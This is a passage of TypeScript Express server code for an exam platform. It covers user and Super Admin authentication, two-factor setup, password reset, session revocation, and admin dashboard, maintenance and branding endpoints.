    const normalized = code.toLowerCase().replace(/\s/g, "");
    for (let i = 0; i < user.twoFactorBackupCodes.length; i++) {
      if (await bcrypt.compare(normalized, user.twoFactorBackupCodes[i])) {
        user.twoFactorBackupCodes.splice(i, 1); // single-use
        await db.upsert("users", user);
        ok = true;
        break;
      }
    }
  }
  if (!ok) {
    await recordAuthAudit(req, "auth.2fa_failed", user.email);
    return res.status(401).json({ error: "Invalid code. Try again." });
  }
  clearPending2fa(res);
  await issueSession(req, res, user, { remember: req.body?.remember as boolean | undefined });
  // Fire-and-forget, same reasoning as rehashIfNeeded above: this can involve a
  // real outbound SMTP send (new-device email), which must never add latency to
  // the login response — a burst of first-time logins (e.g. exam-day check-in)
  // would otherwise queue behind the mail transport's connection pool and stall.
  checkNewDeviceAndAlert(req, user).catch(() => { /* best-effort */ });
  res.json({ user: toSafeUser(user), brandColor: effectiveBrandColor(user.tenantId ?? null) });
});

// Public — the caller isn't signed in yet. The signed, 72h-expiring token from
// the account-setup email IS the authorization; nothing else gates this.
app.post("/api/auth/setup-password", validate(passwordSetupSchema), async (req, res) => {
  const { token, password } = req.body as { token: string; password: string };
  const userId = verifyPasswordSetupToken(token);
  if (!userId) return res.status(400).json({ error: "This setup link is invalid or has expired. Ask your administrator to resend it." });
  const user = db.data!.users.find((u) => u.id === userId);
  if (!user) return res.status(404).json({ error: "Account not found." });
  // Single-use: mustChangePassword flips false the moment setup completes, so
  // a captured/forwarded/re-clicked link can't silently overwrite a password
  // the student already chose for themselves — even though the JWT itself
  // stays cryptographically valid until its 72h expiry.
  if (!user.mustChangePassword) return res.status(400).json({ error: "This setup link has already been used. Sign in with your existing password, or ask your administrator to resend a new one." });
  user.passwordHash = await bcrypt.hash(password, BCRYPT_COST);
  user.mustChangePassword = false;
  user.tokenVersion = (user.tokenVersion ?? 0) + 1; // invalidate anything issued off the old placeholder hash
  await db.upsert("users", user);
  await recordAuthAudit(req, "auth.password_setup_completed", user.email);
  await issueSession(req, res, user);
  res.json({ user: toSafeUser(user), brandColor: effectiveBrandColor(user.tenantId ?? null) });
});

// ---- student self-service password reset (public) ----
// Always answers the same way whether or not the account exists, so this can't
// be used to find out which emails are registered. Students only: staff
// passwords stay administrator/self-managed through the console.
app.post("/api/auth/forgot-password", validate(forgotPasswordSchema), async (req, res) => {
  const { email } = req.body as { email: string };
  res.json({ ok: true });
  const user = db.data!.users.find((u) => u.email.toLowerCase() === String(email).toLowerCase());
  if (!user || user.role !== "candidate") return;
  if (user.tenantId && db.data!.tenants.find((t) => t.id === user.tenantId)?.status === "suspended") return;
  try {
    const url = `${env.appUrl}/reset-password?token=${passwordResetToken(user)}`;
    const tpl = renderEmailTemplate("account.password_reset", { name: user.name });
    const text = `Hi ${user.name},\n\n${tpl.introText}\n\n${url}\n\nThis link works once and expires in 1 hour. If you didn't ask for this, you can ignore this email — your password won't change.\n\n— Oriole`;
    const html = buildHtml(
      `<p style="margin:0 0 12px;font-size:15px;color:#111827"><strong>Hi ${esc(user.name)},</strong></p>
       <p style="margin:0 0 16px">${tpl.introHtml}</p>
       ${ctaButton("Choose a new password", url)}
       <p style="margin:16px 0 0;font-size:13px;color:#6b7280">This link works once and expires in 1 hour. If you didn't ask for this, you can ignore this email — your password won't change.</p>`,
      user.email,
    );
    await sendMail(user.email, tpl.subject, text, html, user.tenantId);
    await recordAuthAudit(req, "auth.password_reset_requested", user.email);
  } catch { /* best-effort; the response has already gone out */ }
});

app.post("/api/auth/reset-password", validate(passwordSetupSchema), async (req, res) => {
  const { token, password } = req.body as { token: string; password: string };
  const user = verifyPasswordResetToken(token);
  if (!user || user.role !== "candidate") {
    return res.status(400).json({ error: "This reset link is invalid or has expired. Request a new one from the sign-in page." });
  }
  user.passwordHash = await bcrypt.hash(password, BCRYPT_COST);
  user.mustChangePassword = false;
  user.tokenVersion = (user.tokenVersion ?? 0) + 1; // sign out anything issued with the old password
  await db.upsert("users", user);
  await revokeAllSessions("user", user.id);
  await recordAuthAudit(req, "auth.password_reset_completed", user.email);
  // No auto sign-in: they go back to the portal and sign in with the new password.
  res.json({ ok: true });
});
app.post("/api/auth/logout", async (req, res) => {
  // Revoke this user's tokens server-side (not just clear the cookie) so a
  // captured session can't be replayed after logout.
  const user = currentUser(req);
  if (user) {
    user.tokenVersion = (user.tokenVersion ?? 0) + 1;
    await db.upsert("users", user);
    await revokeAllSessions("user", user.id);
  }
  clearSession(res);
  res.json({ ok: true });
});

// Ends a Super Admin "log in as" session without touching the impersonated
// admin's own tokenVersion — a real logout (above) revokes every session for
// that account, which would be real collateral damage against an innocent
// tenant admin whose account just happened to be the one being observed.
// This just clears the borrowed cookie; the Super Admin's own session
// (a separate cookie, untouched throughout) is unaffected and still valid.
app.post("/api/admin/impersonation/end", requireAuth, async (req, res) => {
  const impId = currentImpersonatorId(req);
  if (!impId) return res.status(400).json({ error: "Not currently impersonating." });
  const user = currentUser(req)!;
  await recordAudit(req, "impersonation.ended", `${user.name} <${user.email}>`);
  await recordSuperAdminAudit(req, "superadmin.impersonation_ended", `${user.name} <${user.email}>`);
  clearSession(res);
  res.json({ ok: true });
});

// ---- account: 2FA setup / management (any signed-in user) ----
app.post("/api/auth/2fa/setup", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const secret = generateSecret();
  // Encrypted at rest (same AES-256-GCM field encryption used for avatars/
  // snapshots) — a TOTP secret is a long-lived credential, so a DB leak
  // shouldn't hand over every account's second factor in plaintext.
  user.twoFactorPending = encryptString(secret);
  await db.upsert("users", user);
  res.json({ secret, otpauthUrl: otpauthUrl(secret, user.email) });
});

app.post("/api/auth/2fa/enable", requireAuth, validate(twoFaCodeSchema), async (req, res) => {
  const user = currentUser(req)!;
  if (!user.twoFactorPending) return res.status(400).json({ error: "Start setup first." });
  const code = String(req.body?.code ?? "").trim();
  const pendingSecret = decryptString(user.twoFactorPending) ?? "";
  if (!verifyTotp(pendingSecret, code)) return res.status(400).json({ error: "That code didn't match. Check your authenticator app and try again." });
  const backupCodes = generateBackupCodes(10);
  user.twoFactorSecret = user.twoFactorPending; // already encrypted — carry the ciphertext over as-is
  user.twoFactorPending = null;
  user.twoFactorEnabled = true;
  user.twoFactorLastStep = null;
  user.twoFactorBackupCodes = await Promise.all(backupCodes.map((c) => bcrypt.hash(c.toLowerCase(), BCRYPT_COST)));
  await db.upsert("users", user);
  await recordAudit(req, "2fa.enabled", `${user.name} <${user.email}>`);
  res.json({ ok: true, backupCodes }); // plaintext shown exactly once
});

app.post("/api/auth/2fa/disable", requireAuth, validate(twoFaDisableSchema), async (req, res) => {
  const user = currentUser(req)!;
  if (!user.twoFactorEnabled) return res.json({ ok: true });
  // Require the current password OR a valid code to turn it off.
  const password = String(req.body?.password ?? "");
  const code = String(req.body?.code ?? "").trim();
  // Both are verified results (bcrypt / TOTP), not "was something typed in" — an empty value simply fails the check.
  const okPw = await bcrypt.compare(password, user.passwordHash);
  const totpSecret = decryptString(user.twoFactorSecret ?? "") ?? "";
  const okCode = totpSecret !== "" && verifyTotp(totpSecret, code); // no stored secret → no code can ever be valid
  if (!okPw && !okCode) return res.status(401).json({ error: "Enter your password or a current authenticator code to disable 2FA." });
  user.twoFactorEnabled = false;
  user.twoFactorSecret = null;
  user.twoFactorPending = null;
  user.twoFactorLastStep = null;
  user.twoFactorBackupCodes = [];
  await db.upsert("users", user);
  await recordAudit(req, "2fa.disabled", `${user.name} <${user.email}>`);
  res.json({ ok: true });
});

app.get("/api/auth/me", (req, res) => {
  const user = currentUser(req);
  if (!user) return res.json({ user: null });
  const impId = currentImpersonatorId(req);
  const impersonator = impId ? db.data!.superAdmins.find((s) => s.id === impId) : null;
  const impersonatedBy = impersonator ? { superAdminId: impersonator.id, superAdminName: impersonator.name } : null;
  res.json({ user: { ...toSafeUser(user), impersonatedBy }, brandColor: effectiveBrandColor(user.tenantId ?? null) });
});

// ---- Super Admin — fully separate identity, session, and audit trail from
// everything above. See server/superAdminAuth.ts for the isolation rationale.
app.post("/api/super-admin/auth/login", validate(loginSchema), async (req, res) => {
  const { email, password } = req.body as { email: string; password: string };
  const superAdmin = db.data!.superAdmins.find((s) => s.email.toLowerCase() === String(email).toLowerCase());
  // Same timing-safe pattern as tenant login (server/index.ts, /api/auth/login):
  // bcrypt.compare always runs, even for a nonexistent email, against the same
  // DUMMY_BCRYPT_HASH — no email-enumeration timing side-channel.
  let passwordOk: boolean;
  try {
    passwordOk = await compareLoginPassword(String(password), superAdmin?.passwordHash ?? DUMMY_BCRYPT_HASH);
  } catch {
    return res.status(503).json({ error: "Sign-in is temporarily busy. Please retry shortly." });
  }
  if (!superAdmin || !passwordOk || superAdmin.disabled) {
    // A disabled account gets the exact same generic error as a wrong
    // password — revocation status must never be observable from the
    // login response (see the `disabled` field's doc comment in shared/types.ts).
    await recordSuperAdminAuthAudit(req, "superadmin.login_failed", String(email));
    return res.status(401).json({ error: "Invalid email or password." });
  }
  // Same shape as tenant login's 2FA gate: don't issue the real session yet,
  // just a short-lived challenge cookie — the platform-operator account is at
  // least as sensitive as any tenant account.
  if (superAdmin.twoFactorEnabled && superAdmin.twoFactorSecret) {
    issuePendingSuperAdmin2fa(res, superAdmin.id);
    return res.json({ twoFactorRequired: true });
  }
  await issueSuperAdminSession(req, res, superAdmin);
  await recordSuperAdminAudit(req, "superadmin.login", `${superAdmin.name} <${superAdmin.email}>`);
  res.json({ superAdmin: toSafeSuperAdmin(superAdmin) });
});

// Step 2 of a 2FA Super Admin login: verify the authenticator code.
app.post("/api/super-admin/auth/2fa/verify", superAdminTwoFaLimiter, validate(twoFaCodeSchema), async (req, res) => {
  const sid = pendingSuperAdmin2faId(req);
  if (!sid) return res.status(401).json({ error: "Your sign-in session expired. Please log in again." });
  const superAdmin = db.data!.superAdmins.find((s) => s.id === sid);
  if (!superAdmin || !superAdmin.twoFactorEnabled || !superAdmin.twoFactorSecret) {
    clearPendingSuperAdmin2fa(res);
    return res.status(400).json({ error: "Two-factor authentication is not set up." });
  }
  const code = String(req.body?.code ?? "").trim();
  const step = verifyTotpStep(decryptString(superAdmin.twoFactorSecret) ?? "", code);
  let ok = step !== null && step > (superAdmin.twoFactorLastStep ?? -1);
  if (ok) {
    superAdmin.twoFactorLastStep = step;
    await db.upsert("superAdmins", superAdmin);
  }
  if (!ok && superAdmin.twoFactorBackupCodes?.length) {
    const normalized = code.toLowerCase().replace(/\s/g, "");
    for (let i = 0; i < superAdmin.twoFactorBackupCodes.length; i++) {
      if (await bcrypt.compare(normalized, superAdmin.twoFactorBackupCodes[i])) {
        superAdmin.twoFactorBackupCodes.splice(i, 1); // single-use
        await db.upsert("superAdmins", superAdmin);
        ok = true;
        break;
      }
    }
  }
  if (!ok) {
    await recordSuperAdminAuthAudit(req, "superadmin.2fa_failed", superAdmin.email);
    return res.status(401).json({ error: "Invalid code. Try again." });
  }
  clearPendingSuperAdmin2fa(res);
  await issueSuperAdminSession(req, res, superAdmin);
  await recordSuperAdminAudit(req, "superadmin.login", `${superAdmin.name} <${superAdmin.email}>`);
  res.json({ superAdmin: toSafeSuperAdmin(superAdmin) });
});

// ---- Super Admin account: 2FA setup / management (mirrors the tenant-user
// routes above exactly — same TOTP module, same encryption, same backup-code
// scheme — just against superAdmins instead of users). ----
app.post("/api/super-admin/auth/2fa/setup", requireSuperAdmin, async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  const secret = generateSecret();
  superAdmin.twoFactorPending = encryptString(secret);
  await db.upsert("superAdmins", superAdmin);
  res.json({ secret, otpauthUrl: otpauthUrl(secret, superAdmin.email) });
});

app.post("/api/super-admin/auth/2fa/enable", requireSuperAdmin, validate(twoFaCodeSchema), async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  if (!superAdmin.twoFactorPending) return res.status(400).json({ error: "Start setup first." });
  const code = String(req.body?.code ?? "").trim();
  const pendingSecret = decryptString(superAdmin.twoFactorPending) ?? "";
  if (!verifyTotp(pendingSecret, code)) return res.status(400).json({ error: "That code didn't match. Check your authenticator app and try again." });
  const backupCodes = generateBackupCodes(10);
  superAdmin.twoFactorSecret = superAdmin.twoFactorPending;
  superAdmin.twoFactorPending = null;
  superAdmin.twoFactorEnabled = true;
  superAdmin.twoFactorLastStep = null;
  superAdmin.twoFactorBackupCodes = await Promise.all(backupCodes.map((c) => bcrypt.hash(c.toLowerCase(), BCRYPT_COST)));
  await db.upsert("superAdmins", superAdmin);
  await recordSuperAdminAudit(req, "superadmin.2fa_enabled", `${superAdmin.name} <${superAdmin.email}>`);
  res.json({ ok: true, backupCodes });
});

app.post("/api/super-admin/auth/2fa/disable", requireSuperAdmin, validate(twoFaDisableSchema), async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  if (!superAdmin.twoFactorEnabled) return res.json({ ok: true });
  const password = String(req.body?.password ?? "");
  const code = String(req.body?.code ?? "").trim();
  const okPw = await bcrypt.compare(password, superAdmin.passwordHash);
  const totpSecret = decryptString(superAdmin.twoFactorSecret ?? "") ?? "";
  const okCode = totpSecret !== "" && verifyTotp(totpSecret, code); // no stored secret → no code can ever be valid
  if (!okPw && !okCode) return res.status(401).json({ error: "Enter your password or a current authenticator code to disable 2FA." });
  superAdmin.twoFactorEnabled = false;
  superAdmin.twoFactorSecret = null;
  superAdmin.twoFactorPending = null;
  superAdmin.twoFactorLastStep = null;
  superAdmin.twoFactorBackupCodes = [];
  await db.upsert("superAdmins", superAdmin);
  await recordSuperAdminAudit(req, "superadmin.2fa_disabled", `${superAdmin.name} <${superAdmin.email}>`);
  await notifyAllSuperAdmins({
    category: "security", severity: "warning",
    title: "Two-factor authentication disabled",
    body: `${superAdmin.name} <${superAdmin.email}> turned off 2FA on their Super Admin account.`,
  });
  res.json({ ok: true });
});

app.post("/api/super-admin/auth/logout", async (req, res) => {
  const superAdmin = currentSuperAdmin(req);
  if (superAdmin) {
    superAdmin.tokenVersion = (superAdmin.tokenVersion ?? 0) + 1; // server-side revocation, not just cookie clearing
    await db.upsert("superAdmins", superAdmin);
    await revokeAllSessions("superAdmin", superAdmin.id);
    await recordSuperAdminAudit(req, "superadmin.logout", `${superAdmin.name} <${superAdmin.email}>`);
  }
  clearSuperAdminSession(res);
  res.json({ ok: true });
});

app.get("/api/super-admin/auth/me", (req, res) => {
  const superAdmin = currentSuperAdmin(req);
  res.json({ superAdmin: superAdmin ? toSafeSuperAdmin(superAdmin) : null });
});

// One-time gate consuming the bootstrap password, mirroring
// POST /api/me/complete-password-setup for tenant users exactly.
app.post("/api/super-admin/auth/complete-password-setup", requireSuperAdmin, validate(passwordChangeSchema), async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  if (!superAdmin.mustChangePassword) return res.status(400).json({ error: "No password change is required on this account." });
  const { current, password } = req.body ?? {};
  if (!current || !(await bcrypt.compare(String(current), superAdmin.passwordHash))) {
    return res.status(400).json({ error: "Current password is incorrect." });
  }
  await recordSuperAdminAudit(req, "superadmin.first_password_set", superAdmin.name);
  superAdmin.passwordHash = await bcrypt.hash(String(password), BCRYPT_COST);
  superAdmin.mustChangePassword = false;
  superAdmin.tokenVersion = (superAdmin.tokenVersion ?? 0) + 1; // revoke the bootstrap-password-derived session
  await db.upsert("superAdmins", superAdmin);
  await issueSuperAdminSession(req, res, superAdmin);
  res.json({ ok: true });
});

// Real numbers from the one real tenant that exists today — not mocked.
// Institution-count cards are honestly 1/1/0 until the multi-tenant retrofit
// (see the v2.0.0 plan) makes them mean something; that's correct, not a stub.
app.get("/api/super-admin/dashboard", requireSuperAdmin, (_req, res) => {
  const users = db.data!.users;
  const students = users.filter((u) => u.role === "candidate").length;
  const facilitators = users.filter((u) => u.role === "facilitator").length;
  const proctors = users.filter((u) => u.role === "proctor").length;
  const administrators = users.filter((u) => u.role === "admin").length;
  const activeExams = db.data!.exams.filter((e) => e.status === "published").length;
  const startOfToday = new Date(); startOfToday.setHours(0, 0, 0, 0);
  const examsToday = db.data!.attempts.filter((a) => new Date(a.startedAt).getTime() >= startOfToday.getTime()).length;
  const liveSessions = db.data!.attempts.filter((a) => a.status === "in_progress").length;
  const tenants = db.data!.tenants;
  // Real, platform-wide MFA adoption among staff accounts (admin/facilitator/
  // proctor) — candidates aren't counted since 2FA is a staff-security
  // concern, not something we prompt students to enable.
  const staff = users.filter((u) => u.role === "admin" || u.role === "facilitator" || u.role === "proctor");
  const mfaAdoptionPct = staff.length ? Math.round((staff.filter((u) => u.twoFactorEnabled).length / staff.length) * 100) : 0;
  res.json({
    institutions: {
      total: tenants.length,
      active: tenants.filter((t) => t.status === "active").length,
      suspended: tenants.filter((t) => t.status === "suspended").length,
    },
    users: { total: users.length, students, facilitators, proctors, administrators },
    exams: { active: activeExams, today: examsToday },
    liveSessions,
    platformUptimeSeconds: process.uptime(),
    mfaAdoptionPct,
  });
});

// Platform Analytics — cross-school trends and breakdowns nothing else on the
// platform shows (unlike System Health/Status Overview, which would duplicate
// the tenant-side page and the public status page, so those stay unbuilt —
// see the "Platform" nav group's own comment). Computed live from each
// record's own createdAt, not a separate rollup table — cheap at this data
// volume and always exactly correct, no sync-drift risk.
app.get("/api/super-admin/analytics", requireSuperAdmin, (_req, res) => {
  const days = 30;
  const dayKey = (iso: string) => iso.slice(0, 10); // YYYY-MM-DD, UTC
  const todayKey = new Date().toISOString().slice(0, 10);
  // No student-signups line here: User has no createdAt field at all (never
  // added — students are provisioned by an admin, not self-registered), so a
  // "students created" trend would just be a permanent flat zero. Schools and
  // exams both have a real createdAt, so those stay honest.
  const buckets: { date: string; schools: number; exams: number }[] = [];
  for (let i = days - 1; i >= 0; i--) {
    const d = new Date(); d.setUTCDate(d.getUTCDate() - i);
    buckets.push({ date: d.toISOString().slice(0, 10), schools: 0, exams: 0 });
  }
  const byDate = new Map(buckets.map((b) => [b.date, b]));
  for (const t of db.data!.tenants) { const b = byDate.get(dayKey(t.createdAt)); if (b) b.schools++; }
  for (const e of db.data!.exams) { const b = byDate.get(dayKey(e.createdAt)); if (b) b.exams++; }

  const plans = db.data!.plans;
  const planDistribution = [
    ...plans.map((p) => ({ planId: p.id, planName: p.name, count: db.data!.tenants.filter((t) => t.planId === p.id).length })),
    { planId: null, planName: "No plan assigned", count: db.data!.tenants.filter((t) => !t.planId).length },
  ].filter((row) => row.count > 0);

  const topInstitutions = db.data!.tenants
    .map((t) => ({
      id: t.id, name: t.name, status: t.status,
      students: db.data!.users.filter((u) => u.tenantId === t.id && u.role === "candidate").length,
      exams: db.data!.exams.filter((e) => e.tenantId === t.id).length,
      createdAt: t.createdAt,
    }))
    .sort((a, b) => b.students - a.students)
    .slice(0, 10);

  res.json({ trend: buckets, planDistribution, topInstitutions, generatedFor: todayKey });
});

// Monitoring — "Live Platform" / "Active Users" / "Active Exams" / "Active
// Sessions" are all really the same underlying fact (who's mid-exam right
// now) sliced 4 different ways, so this is one endpoint backing one page
// rather than 4 near-identical builds. Genuinely NOT a duplicate of the
// tenant-side /admin/live — that shows one school's own live sessions; a
// tenant admin can never see another school's, which is exactly what this
// aggregates across every school at once.
app.get("/api/super-admin/monitoring", requireSuperAdmin, (_req, res) => {
  const inProgress = db.data!.attempts.filter((a) => a.status === "in_progress");
  const sessions = inProgress.map((a) => {
    const exam = db.data!.exams.find((e) => e.id === a.examId);
    const candidate = db.data!.users.find((u) => u.id === a.candidateId);
    const tenant = db.data!.tenants.find((t) => t.id === a.tenantId);
    const deadline = new Date(a.startedAt).getTime() + a.durationMinutes * 60_000;
    return {
      attemptId: a.id, tenantName: tenant?.name ?? "Unknown", examTitle: exam?.title ?? "Unknown",
      candidateName: candidate?.name ?? "Unknown", startedAt: a.startedAt, deadline: new Date(deadline).toISOString(),
    };
  }).sort((a, b) => a.deadline.localeCompare(b.deadline));
  res.json({
    sessions,
    activeUserCount: new Set(inProgress.map((a) => a.candidateId)).size,
    activeExamCount: new Set(inProgress.map((a) => a.examId)).size,
  });
});

// Infrastructure — real, already-tracked platform internals surfaced in one
// place: row counts per collection (Database), library resource file sizes
// (Storage — the only stored-file size the schema tracks; webcam/ID photos
// aren't sized so aren't counted), delivery stats from the real email log
// (Email Services), and the real scheduled-job run history (Queues — this
// app has no message queue, but "background jobs that run on a schedule" is
// the closest real equivalent). No Cache section: there is no cache layer
// anywhere in this app, so the frontend shows that honestly rather than a
// fabricated hit-rate.
app.get("/api/super-admin/infrastructure", requireSuperAdmin, async (_req, res) => {
  const tables = Object.entries(db.data!)
    .map(([name, rows]) => ({ name, rows: Array.isArray(rows) ? rows.length : 0 }))
    .sort((a, b) => b.rows - a.rows);
  const totalRows = tables.reduce((s, t) => s + t.rows, 0);

  const storageBytes = db.data!.books.reduce((s, b) => s + (b.fileSize ?? 0), 0);

  const recentEmails = await emailStore.recent(200);
  const sent = recentEmails.filter((e) => e.delivery === "sent").length;
  const failed = recentEmails.filter((e) => e.delivery === "failed").length;
  const logged = recentEmails.filter((e) => e.delivery === "logged" || !e.delivery).length;
  const recentFailures = recentEmails.filter((e) => e.delivery === "failed").slice(0, 10)
    .map((e) => ({ to: e.to, subject: e.subject, error: e.error ?? null, sentAt: e.sentAt, provider: e.provider ?? null }));

  res.json({
    database: { tables, totalRows },
    storage: { bytes: storageBytes, resourceCount: db.data!.books.length },
    email: { total: recentEmails.length, sent, failed, logged, provider: recentEmails[0]?.provider ?? null, recentFailures },
    queues: { jobs: jobStatuses() },
  });
});

// Security Center — the super-admin audit trail (login/logout/password events
// today) plus its own hash-chain integrity check. Mirrors GET /api/admin/audit-logs
// exactly, against superAdminAuditStore instead of auditStore. Rate-limit
// "state" itself isn't queryable (express-rate-limit keeps in-memory counters
// with no introspection API) — this reports the limiters' configured
// window/max from the same env vars security.ts reads, not live counts.
app.get("/api/super-admin/audit-logs", requireSuperAdmin, async (_req, res) => {
  res.json({
    logs: await superAdminAuditStore.recent(200),
    integrity: await superAdminAuditStore.verifyChain(),
    rateLimits: {
      tenantAuth: { windowMinutes: 15, max: Number(process.env.AUTH_RATE_LIMIT ?? 20) },
      superAdminAuth: { windowMinutes: 15, max: Number(process.env.SUPER_ADMIN_AUTH_RATE_LIMIT ?? 20) },
      api: { windowMinutes: 1, max: Number(process.env.API_RATE_LIMIT ?? 600) },
    },
  });
});

// Voluntary password change — mirrors POST /api/me/password exactly, distinct
// from complete-password-setup above (which only fires once, gated by
// mustChangePassword). This one works any time, for any already-authenticated
// Super Admin, same as a tenant admin rotating their own password.
app.post("/api/super-admin/auth/password", requireSuperAdmin, validate(passwordChangeSchema), async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  const { current, password } = req.body as { current: string; password: string };
  if (!current || !(await bcrypt.compare(String(current), superAdmin.passwordHash))) {
    return res.status(400).json({ error: "Current password is incorrect." });
  }
  await recordSuperAdminAudit(req, "superadmin.password_changed", superAdmin.name);
  superAdmin.passwordHash = await bcrypt.hash(String(password), BCRYPT_COST);
  superAdmin.tokenVersion = (superAdmin.tokenVersion ?? 0) + 1;
  await db.upsert("superAdmins", superAdmin);
  await issueSuperAdminSession(req, res, superAdmin);
  res.json({ ok: true });
});

app.patch("/api/super-admin/profile", requireSuperAdmin, async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  const name = String(req.body?.name ?? "").trim();
  if (!name || name.length > 120) return res.status(400).json({ error: "Name must be 1–120 characters." });
  superAdmin.name = name;
  await db.upsert("superAdmins", superAdmin);
  await recordSuperAdminAudit(req, "superadmin.profile.updated", name);
  res.json({ superAdmin: toSafeSuperAdmin(superAdmin) });
});

// Real session management for the Super Admin's own account — same
// "see my devices, kill just this one" capability tenant users get.
app.get("/api/super-admin/auth/sessions", requireSuperAdmin, (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  const currentId = currentSuperAdminSessionId(req);
  const sessions = listSessions("superAdmin", superAdmin.id).map((s) => ({ ...s, isCurrent: s.id === currentId }));
  res.json({ sessions });
});

app.post("/api/super-admin/auth/sessions/:id/revoke", requireSuperAdmin, async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  const ok = await revokeSession("superAdmin", superAdmin.id, String(req.params.id));
  if (!ok) return res.status(404).json({ error: "Session not found." });
  await recordSuperAdminAudit(req, "superadmin.session_revoked", `Revoked one session for ${superAdmin.name} <${superAdmin.email}>`);
  res.json({ ok: true });
});

// System Information — process/OS-level detail no tenant admin view shows at
// all (AdminSystemHealth.tsx surfaces app-level status; this is the raw
// runtime a tenant admin has no reason to ever see).
app.get("/api/super-admin/system-info", requireSuperAdmin, (_req, res) => {
  const mem = process.memoryUsage();
  res.json({
    node: process.version,
    pid: process.pid,
    platform: os.platform(),
    release: os.release(),
    arch: os.arch(),
    cpuCount: os.cpus().length,
    totalMemBytes: os.totalmem(),
    freeMemBytes: os.freemem(),
    processMemory: { rss: mem.rss, heapUsed: mem.heapUsed, heapTotal: mem.heapTotal },
    uptimeSeconds: Math.round(process.uptime()),
    loadAvg: os.loadavg(),
  });
});

app.get("/api/super-admin/maintenance", requireSuperAdmin, (_req, res) => {
  const m = db.data!.maintenance.find((r) => r.id === "platform");
  res.json(m ?? { id: "platform", enabled: false, message: "", updatedAt: null, updatedBy: null });
});

app.patch("/api/super-admin/maintenance", requireSuperAdmin, async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  const enabled = !!req.body?.enabled;
  const message = String(req.body?.message ?? "").slice(0, 500);
  const record = {
    id: "platform" as const,
    enabled,
    message,
    updatedAt: new Date().toISOString(),
    updatedBy: superAdmin.name,
  };
  db.data!.maintenance = [record];
  await db.upsert("maintenance", record);
  // Manually turning it off must win over a still-"active" scheduled window —
  // otherwise the 60s sweep below would just turn it back on at its next
  // tick, silently fighting the operator's explicit action.
  if (!enabled) {
    for (const w of db.data!.maintenanceWindows) {
      if (w.status === "active") { w.status = "cancelled"; await db.upsert("maintenanceWindows", w); }
    }
  }
  await recordSuperAdminAudit(req, enabled ? "superadmin.maintenance.enabled" : "superadmin.maintenance.disabled", message || "(no message)");
  res.json(record);
});

// Maintenance Queue — schedule a window in advance rather than toggling
// Maintenance Mode by hand at the time. A 60s sweep (below, near the other
// periodic sweeps) activates/completes windows as their times are reached.
app.get("/api/super-admin/maintenance/windows", requireSuperAdmin, (_req, res) => {
  const windows = [...db.data!.maintenanceWindows].sort((a, b) => b.startAt.localeCompare(a.startAt));
  res.json({ windows });
});

app.post("/api/super-admin/maintenance/windows", requireSuperAdmin, validate(maintenanceWindowCreateSchema), async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  const { startAt, endAt, message } = req.body as { startAt: string; endAt: string; message: string };
  const window: MaintenanceWindow = {
    id: nanoid(10), startAt: new Date(startAt).toISOString(), endAt: new Date(endAt).toISOString(), message,
    status: "scheduled", createdAt: now(), createdBy: superAdmin.name,
  };
  db.data!.maintenanceWindows.push(window);
  await db.upsert("maintenanceWindows", window);
  await recordSuperAdminAudit(req, "superadmin.maintenance.window_scheduled", `${window.startAt} → ${window.endAt}: ${message || "(no message)"}`);
  await notifyAllTenantAdmins({
    category: "maintenance", severity: "warning",
    title: "Scheduled maintenance",
    body: message || `The platform will be briefly unavailable from ${new Date(window.startAt).toLocaleString()} to ${new Date(window.endAt).toLocaleString()}.`,
  });
  res.status(201).json({ window });
});

app.post("/api/super-admin/maintenance/windows/:id/cancel", requireSuperAdmin, async (req, res) => {
  const window = db.data!.maintenanceWindows.find((w) => w.id === req.params.id);
  if (!window) return res.status(404).json({ error: "Not found." });
  if (window.status !== "scheduled" && window.status !== "active") return res.status(400).json({ error: "Only a scheduled or active window can be cancelled." });
  const wasActive = window.status === "active";
  window.status = "cancelled";
  await db.upsert("maintenanceWindows", window);
  // If it was actively suppressing the platform right now, turning the
  // window off must also turn Maintenance Mode itself back off — otherwise
  // cancelling looks like it worked but the platform stays down.
  if (wasActive) {
    const record = { id: "platform" as const, enabled: false, message: "", updatedAt: now(), updatedBy: currentSuperAdmin(req)!.name };
    db.data!.maintenance = [record];
    await db.upsert("maintenance", record);
  }
  await recordSuperAdminAudit(req, "superadmin.maintenance.window_cancelled", `${window.startAt} → ${window.endAt}`);
  res.json({ window });
});

// Branding Defaults — the accent color a school's Admin console starts on.
// A tenant's own OrgSettings.brandColor (set from their own Settings page)
// always wins over this; see effectiveBrandColor() in server/tenant.ts.
app.get("/api/super-admin/branding", requireSuperAdmin, (_req, res) => {
  const b = db.data!.branding.find((r) => r.id === "platform");
  res.json(b ?? { id: "platform", defaultBrandColor: "#c6ff34", updatedAt: null, updatedBy: null });
});

app.patch("/api/super-admin/branding", requireSuperAdminOwner, validate(brandingUpdateSchema), async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  const record = {
    id: "platform" as const,
    defaultBrandColor: (req.body as { defaultBrandColor: string }).defaultBrandColor,
    updatedAt: now(),
    updatedBy: superAdmin.name,
  };
  db.data!.branding = [record];
  await db.upsert("branding", record);
  await recordSuperAdminAudit(req, "superadmin.branding.updated", record.defaultBrandColor);
  res.json(record);
});

// Email Templates — scoped to subject + intro paragraph only (see
// server/emailTemplates.ts). Lists every curated template with its current
// effective text (override if set, default otherwise) so the UI never has to
// separately fetch "what's the default" to show a diff.
app.get("/api/super-admin/email-templates", requireSuperAdmin, (_req, res) => {
  const templates = EMAIL_TEMPLATE_DEFS.map((def) => {
    const override = db.data!.emailTemplates.find((t) => t.id === def.key);
    return {
      key: def.key,
      label: def.label,
      description: def.description,
      variables: def.variables,
      defaultSubject: def.defaultSubject,
      defaultIntro: def.defaultIntro,
      subject: override?.subject || def.defaultSubject,
      intro: override?.intro || def.defaultIntro,
      customized: !!override,
      updatedAt: override?.updatedAt ?? null,
      updatedBy: override?.updatedBy ?? null,
    };
  });
  res.json({ templates });
});

app.patch("/api/super-admin/email-templates/:key", requireSuperAdmin, async (req, res) => {
